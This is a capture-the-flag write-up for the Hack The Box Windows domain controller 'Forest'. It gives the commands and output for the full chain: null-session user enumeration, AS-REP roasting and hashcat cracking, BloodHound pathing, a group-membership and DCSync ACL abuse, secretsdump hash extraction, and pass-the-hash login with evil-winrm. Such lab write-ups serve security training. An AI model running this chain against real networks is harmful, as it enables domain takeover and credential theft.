# Forest

## Goal

Deduce the vulnerability, exploit it to gain access, then escalate privileges

---

## Steps

---

First, I did

```
nmap -sC -sV [TARGET_IP]

Starting Nmap 7.95 ( https://nmap.org ) at 2026-08-19 21:47 EDT
Nmap scan report for [TARGET_IP]
Host is up (0.81s latency).
Not shown: 987 closed tcp ports (conn-refused)
PORT      STATE SERVICE      VERSION
53/tcp    open  domain       Simple DNS Plus
88/tcp    open  kerberos-sec Microsoft Windows Kerberos (server time: 2026-08-20 01:52:46Z)
135/tcp   open  msrpc        Microsoft Windows RPC
139/tcp   open  netbios-ssn  Microsoft Windows netbios-ssn
389/tcp   open  ldap         Microsoft Windows Active Directory LDAP (Domain: htb.local, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds Windows Server 2016 Standard 14393 microsoft-ds (workgroup: HTB)
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http   Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap         Microsoft Windows Active Directory LDAP (Domain: htb.local, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
5985/tcp  open  http         Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
50002/tcp open  msrpc        Microsoft Windows RPC
Service Info: Host: FOREST; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb-os-discovery:
|   OS: Windows Server 2016 Standard 14393 (Windows Server 2016 Standard 6.3)
|   Computer name: FOREST
|   NetBIOS computer name: FOREST\x00
|   Domain name: htb.local
|   Forest name: htb.local
|   FQDN: FOREST.htb.local
|_  System time: 2026-08-19T18:53:41-07:00
| smb-security-mode:
|   account_used: <blank>
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: required
| smb2-time:
|   date: 2026-08-20T01:53:43
|_  start_date: 2026-08-20T01:43:19
| smb2-security-mode:
|   3:1:1:
|_    Message signing enabled and required
|_clock-skew: mean: 2h25m27s, deviation: 4h02m30s, median: 5m26s

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 69.96 seconds

```

I’ve done enum4linux and I assume the answer is in there but I just can’t find it, but I tried smbmap -H [TARGET_IP] and nothing, no shares open, couldn’t find anything with smbclient -N -L //[TARGET_IP]/, when I did this


```
crackmapexec smb [TARGET_IP] -u '' -p ''
SMB         [TARGET_IP]   445    FOREST           [*] Windows Server 2016 Standard 14393 x64 (name:FOREST) (domain:htb.local) (signing:True) (SMBv1:True) (Null Auth:True)
SMB         [TARGET_IP]   445    FOREST           [+] htb.local\:
```


then i tried this

```
evil-winrm -i [TARGET_IP] -u '' -p ''

Evil-WinRM shell v3.5

Warning: Remote path completions is disabled due to ruby limitation: undefined method quoting_detection_proc' for module Reline

Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion

Info: Establishing connection to remote endpoint

Error: An error of type WinRM::WinRMAuthorizationError happened, message is WinRM::WinRMAuthorizationError

Error: Exiting with code 1
```


then this


```
rpcclient -U "" -N [TARGET_IP]
rpcclient $> ls
command not found: ls
rpcclient $> enumdomusers
user:[ADMIN_USER] rid:[0x1f4]
user:[GUEST_USER] rid:[0x1f5]
user:[KERBEROS_SERVICE_USER] rid:[0x1f6]
user:[DEFAULT_USER] rid:[0x1f7]
user:[ENUM_USER_05] rid:[0x463]
user:[ENUM_USER_06] rid:[0x464]
user:[ENUM_USER_07] rid:[0x465]
user:[ENUM_USER_08] rid:[0x466]
user:[ENUM_USER_09] rid:[0x467]
user:[ENUM_USER_10] rid:[0x468]
user:[ENUM_USER_11] rid:[0x469]
user:[ENUM_USER_12] rid:[0x46a]
user:[ENUM_USER_13] rid:[0x46b]
user:[ENUM_USER_14] rid:[0x46c]
user:[ENUM_USER_15] rid:[0x46e]
user:[ENUM_USER_16] rid:[0x46f]
user:[ENUM_USER_17] rid:[0x470]
user:[ENUM_USER_18] rid:[0x471]
user:[ENUM_USER_19] rid:[0x472]
user:[ENUM_USER_20] rid:[0x473]
user:[ENUM_USER_21] rid:[0x474]
user:[ENUM_USER_22] rid:[0x475]
user:[ENUM_USER_23] rid:[0x476]
user:[ENUM_USER_24] rid:[0x477]
user:[ENUM_USER_25] rid:[0x478]
user:[ENUM_USER_26] rid:[0x479]
user:[ENUM_USER_27] rid:[0x47a]
user:[SERVICE_USER] rid:[0x47b]
user:[ENUM_USER_29] rid:[0x47e]
user:[ENUM_USER_30] rid:[0x47f]
user:[ENUM_USER_31] rid:[0x480]
rpcclient $> enumdomgroups
group:[Enterprise Read-only Domain Controllers] rid:[0x1f2]
group:[Domain Admins] rid:[0x200]
group:[Domain Users] rid:[0x201]
group:[Domain Guests] rid:[0x202]
group:[Domain Computers] rid:[0x203]
group:[Domain Controllers] rid:[0x204]
group:[Schema Admins] rid:[0x206]
group:[Enterprise Admins] rid:[0x207]
group:[Group Policy Creator Owners] rid:[0x208]
group:[Read-only Domain Controllers] rid:[0x209]
group:[Cloneable Domain Controllers] rid:[0x20a]
group:[Protected Users] rid:[0x20d]
group:[Key Admins] rid:[0x20e]
group:[Enterprise Key Admins] rid:[0x20f]
group:[DnsUpdateProxy] rid:[0x44e]
group:[Organization Management] rid:[0x450]
group:[Recipient Management] rid:[0x451]
group:[View-Only Organization Management] rid:[0x452]
group:[Public Folder Management] rid:[0x453]
group:[UM Management] rid:[0x454]
group:[Help Desk] rid:[0x455]
group:[Records Management] rid:[0x456]
group:[Discovery Management] rid:[0x457]
group:[Server Management] rid:[0x458]
group:[Delegated Setup] rid:[0x459]
group:[Hygiene Management] rid:[0x45a]
group:[Compliance Management] rid:[0x45b]
group:[Security Reader] rid:[0x45c]
group:[Security Administrator] rid:[0x45d]
group:[Exchange Servers] rid:[0x45e]
group:[Exchange Trusted Subsystem] rid:[0x45f]
group:[Managed Availability Servers] rid:[0x460]
group:[Exchange Windows Permissions] rid:[0x461]
group:[ExchangeLegacyInterop] rid:[0x462]
group:[$D31000-NSEL5BRJ63V7] rid:[0x46d]
group:[Service Accounts] rid:[0x47c]
group:[Privileged IT Accounts] rid:[0x47d]
group:[test] rid:[0x13ed]
```


Since I now have usernames, I create a users.txt with

```
[ENUM_USER_26]
[ENUM_USER_27]
[SERVICE_USER]
[ENUM_USER_29]
[ENUM_USER_30]
[ENUM_USER_31]
```

And then I use the technique known as AS-REP roasting (which targets user accounts with the "Do not require Kerberos pre-authentication"
setting enabled because port 88 is open)


```
GetNPUsers.py htb.local/ -usersfile users.txt -dc-ip [TARGET_IP] -no-pass -request
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[-] User [ENUM_USER_26] doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User [ENUM_USER_27] doesn't have UF_DONT_REQUIRE_PREAUTH set
[ASREP_HASH]
[-] User [ENUM_USER_29] doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User [ENUM_USER_30] doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User [ENUM_USER_31] doesn't have UF_DONT_REQUIRE_PREAUTH set
```

and with that I have gotten the password hash, so I do


```
hashcat --identify hash.txt
The following hash-mode match the structure of your input hash:

      # | Name                                                       | Category
  ======+============================================================+======================================
  18200 | Kerberos 5, etype 23, AS-REP                               | Network Protocol

```

to find the suggested mode, and then I do


```
hashcat -m 18200 hash.txt /usr/share/wordlists/rockyou.txt.gz
```


And I get the password

user - [SERVICE_USER]
pass - [SERVICE_PASSWORD]

Next, I find the user flag on the Desktop.

After that, I ran the command


```
bloodhound-ce-python -d htb.local -u [SERVICE_USER] -p '[SERVICE_PASSWORD]' -c all -ns [TARGET_IP] --zip
```

and then send that zip file over to BloodHound, then on there I traced the user to admin, and I saw GenericAll on Exchange Windows Permissions, so I followed BloodHound
and used the command


```
net rpc group addmem "Exchange Windows Permissions" [SERVICE_USER] -U 'htb.local/[SERVICE_USER]%[SERVICE_PASSWORD]' -S [TARGET_IP]
```


then I do


```
dacledit.py -action 'write' -rights 'DCSync' -principal '[SERVICE_USER]' -target-dn 'DC=htb,DC=local' 'htb.local'/'[SERVICE_USER]':'[SERVICE_PASSWORD]'

dacledit.py -action 'read' -principal '[SERVICE_USER]' -target-dn 'DC=htb,DC=local' 'htb.local/[SERVICE_USER]:[SERVICE_PASSWORD]' -dc-ip [TARGET_IP]

secretsdump.py 'htb.local/[SERVICE_USER]:[SERVICE_PASSWORD]@[TARGET_IP]'
```


then with that I get the NT hash


```
htb.local\[ADMIN_USER]:500:[ADMIN_LM_HASH]:[ADMIN_NT_HASH]:::
```


So I’d want


hash - [ADMIN_LM_HASH]:[ADMIN_NT_HASH]

I use the NT hash for Evil-WinRM.

Then finally I do


```
evil-winrm -i [TARGET_IP] -u '[ADMIN_USER]' -H '[ADMIN_NT_HASH]'
```


Then I find the root.txt flag on the Desktop.
